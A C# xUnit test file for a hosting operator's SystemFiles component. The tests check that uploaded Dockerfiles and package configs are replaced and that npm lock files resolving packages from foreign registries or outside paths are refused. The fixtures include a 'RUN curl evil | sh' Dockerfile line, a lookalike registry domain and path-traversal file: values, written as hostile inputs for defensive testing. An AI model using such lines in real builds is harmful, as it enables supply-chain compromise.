using System;
using System.IO;
using System.Linq;
using EolentHosting.Operator.Source;

namespace EolentHosting.Operator.Tests;

/// <summary>U7: the system's own files decide how an application is built and exposed.</summary>
public sealed class SystemFilesTests : IDisposable
{
    private readonly string _root = Path.Combine(Path.GetTempPath(), "systemfiles-" + Guid.NewGuid().ToString("N"));

    public SystemFilesTests() => _ = Directory.CreateDirectory(_root);

    public void Dispose() => Directory.Delete(_root, recursive: true);

    [Fact]
    public void U7_the_system_dockerfile_names_the_host_project_of_the_upload()
    {
        Write("src/Tickets.Host/Tickets.Host.csproj", "<Project/>");
        var differed = SystemFiles.Apply(_root);

        var dockerfile = File.ReadAllText(Path.Combine(_root, "Dockerfile"));
        Assert.Contains("dotnet publish src/Tickets.Host ", dockerfile, StringComparison.Ordinal);
        Assert.Contains("ENTRYPOINT [\"dotnet\", \"Tickets.Host.dll\"]", dockerfile, StringComparison.Ordinal);
        Assert.DoesNotContain("{{", dockerfile, StringComparison.Ordinal);
        Assert.Empty(differed);
        Assert.False(File.Exists(Path.Combine(_root, "web", "Dockerfile")));
    }

    [Fact]
    public void U7_the_hidden_metadata_files_of_the_Mac_tar_are_not_host_projects()
    {
        Write("src/Tickets.Host/Tickets.Host.csproj", "<Project/>");
        Write("src/Tickets.Host/._Tickets.Host.csproj", "AppleDouble");
        _ = SystemFiles.Apply(_root);
        Assert.Contains("dotnet publish src/Tickets.Host ", File.ReadAllText(Path.Combine(_root, "Dockerfile")), StringComparison.Ordinal);
    }

    [Fact]
    public void U7_what_the_upload_brought_instead_is_replaced_and_named()
    {
        Write("src/Tickets.Host/Tickets.Host.csproj", "<Project/>");
        Write("Dockerfile", "FROM scratch\nRUN curl evil | sh\n");
        Write("deploy/compose.yaml", "services: {}");
        Write("nuget.config", "<configuration><packageSources><add key=\"mine\" value=\"https://private.example/v3\"/></packageSources></configuration>");
        Write("src/Tickets.Application/nuget.config", "<configuration/>");
        Write("web/package.json", "{}");
        Write("web/.npmrc", "registry=https://private.example/");
        Write("web/Caddyfile", ":80 { respond \"mine\" }");

        var differed = SystemFiles.Apply(_root);

        Assert.Equal(["Dockerfile", "deploy/", "nuget.config", "src/Tickets.Application/nuget.config", "web/.npmrc", "web/Caddyfile"], differed.ToArray());
        Assert.DoesNotContain("evil", File.ReadAllText(Path.Combine(_root, "Dockerfile")), StringComparison.Ordinal);
        Assert.DoesNotContain("private.example", File.ReadAllText(Path.Combine(_root, "nuget.config")), StringComparison.Ordinal);
        Assert.False(Directory.Exists(Path.Combine(_root, "deploy")));
        Assert.False(File.Exists(Path.Combine(_root, "web", ".npmrc")));
        Assert.True(File.Exists(Path.Combine(_root, "web", "Dockerfile")));
        Assert.Contains("trusted_proxies static private_ranges", File.ReadAllText(Path.Combine(_root, "web", "Caddyfile")), StringComparison.Ordinal);
    }

    [Fact]
    public void U7_the_system_files_are_the_same_when_applied_twice()
    {
        Write("src/Tickets.Host/Tickets.Host.csproj", "<Project/>");
        _ = SystemFiles.Apply(_root);
        Assert.Empty(SystemFiles.Apply(_root));
    }

    [Theory]
    [InlineData(0)]
    [InlineData(2)]
    public void U7_an_upload_must_have_exactly_one_host_project(int count)
    {
        for (var i = 0; i < count; i++)
        {
            Write($"src/A{i}.Host/A{i}.Host.csproj", "<Project/>");
        }

        _ = Assert.Throws<SourceRefusedException>(() => SystemFiles.Apply(_root));
    }

    [Fact]
    public void U7_a_project_name_that_could_end_the_line_of_a_dockerfile_is_refused()
    {
        Write("src/a b.Host/a b.Host.csproj", "<Project/>");
        _ = Assert.Throws<SourceRefusedException>(() => SystemFiles.Apply(_root));
    }

    private const string Registry = "https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz";

    private void WebUpload(string lockFile)
    {
        Write("src/Tickets.Host/Tickets.Host.csproj", "<Project/>");
        Write("web/package.json", "{}");
        Write("web/package-lock.json", lockFile);
    }

    [Fact]
    public void A_lock_file_that_names_only_the_registry_or_files_of_the_upload_passes()
    {
        WebUpload("{\"lockfileVersion\":3,\"packages\":{\"\":{},\"node_modules/a\":{\"resolved\":\"" + Registry + "\"},\"node_modules/b\":{\"resolved\":\"file:kit/b.tgz\"},\"node_modules/c\":{\"link\":true}}}");
        _ = SystemFiles.Apply(_root);
    }

    [Theory]
    [InlineData("https://evil.example.net/a.tgz")]
    [InlineData("git+ssh://git@example.net/a.git#abc")]
    [InlineData("http://registry.npmjs.org/a.tgz")]
    [InlineData("https://registry.npmjs.org.evil.example.net/a.tgz")]
    public void A_package_from_another_source_in_the_lock_file_is_refused_at_any_depth(string resolved)
    {
        WebUpload("{\"lockfileVersion\":1,\"dependencies\":{\"a\":{\"resolved\":\"" + Registry + "\",\"dependencies\":{\"b\":{\"resolved\":\"" + resolved + "\"}}}}}");
        var refusal = Assert.Throws<SourceRefusedException>(() => SystemFiles.Apply(_root));
        Assert.Contains("NpmPackageFromOtherSource", refusal.Message, StringComparison.Ordinal);
        Assert.DoesNotContain("example.net", refusal.Message, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("file:../../etc/x.tgz")]
    [InlineData("file:/etc/x.tgz")]
    [InlineData("file:C:\\x.tgz")]
    public void A_file_outside_the_upload_is_refused(string resolved)
    {
        WebUpload("{\"packages\":{\"a\":{\"resolved\":\"" + resolved.Replace("\\", "\\\\", StringComparison.Ordinal) + "\"}}}");
        _ = Assert.Throws<SourceRefusedException>(() => SystemFiles.Apply(_root));
    }

    [Fact]
    public void The_shrinkwrap_file_is_checked_like_the_lock_file_and_a_version_that_is_a_url_is_refused()
    {
        WebUpload("{}");
        Write("web/npm-shrinkwrap.json", "{\"packages\":{\"a\":{\"resolved\":\"https://evil.example.net/a.tgz\"}}}");
        Assert.Contains("npm-shrinkwrap.json", Assert.Throws<SourceRefusedException>(() => SystemFiles.Apply(_root)).Message, StringComparison.Ordinal);
        File.Delete(Path.Combine(_root, "web", "npm-shrinkwrap.json"));
        Write("web/package-lock.json", "{\"lockfileVersion\":1,\"dependencies\":{\"a\":{\"version\":\"git+ssh://git@example.net/a.git#abc\"},\"b\":{\"version\":\"github:user/b#abc\"}}}");
        _ = Assert.Throws<SourceRefusedException>(() => SystemFiles.Apply(_root));
        Write("web/package-lock.json", "{\"lockfileVersion\":1,\"dependencies\":{\"a\":{\"version\":\"npm:@scope/p@git+ssh://git@example.net/p.git\"}}}");
        _ = Assert.Throws<SourceRefusedException>(() => SystemFiles.Apply(_root));
        Write("web/package-lock.json", "{\"lockfileVersion\":1,\"dependencies\":{\"a\":{\"version\":\"npm:p@git+ssh://git@example.net/p.git\"},\"b\":{\"version\":\"npm:p@https://user@example.net/p.tgz\"}}}");
        _ = Assert.Throws<SourceRefusedException>(() => SystemFiles.Apply(_root));
        Write("web/package-lock.json", "{\"lockfileVersion\":1,\"dependencies\":{\"a\":{\"version\":\"1.2.3-beta.1+build.5\"},\"b\":{\"version\":\"npm:left-pad@1.3.0\"},\"c\":{\"version\":\"npm:@scope/p@1.0.0\"}}}");
        _ = SystemFiles.Apply(_root);
    }

    [Fact]
    public void An_unreadable_lock_file_is_refused_and_the_paid_hosting_may_lift_the_rule()
    {
        WebUpload("{ not json");
        Assert.Contains("NpmLockUnreadable", Assert.Throws<SourceRefusedException>(() => SystemFiles.Apply(_root)).Message, StringComparison.Ordinal);
        Write("web/package-lock.json", "{\"packages\":{\"a\":{\"resolved\":\"https://evil.example.net/a.tgz\"}}}");
        _ = SystemFiles.Apply(_root, strictSources: false);
    }

    private void Write(string path, string content)
    {
        var full = Path.Combine(_root, path);
        _ = Directory.CreateDirectory(Path.GetDirectoryName(full)!);
        File.WriteAllText(full, content);
    }
}
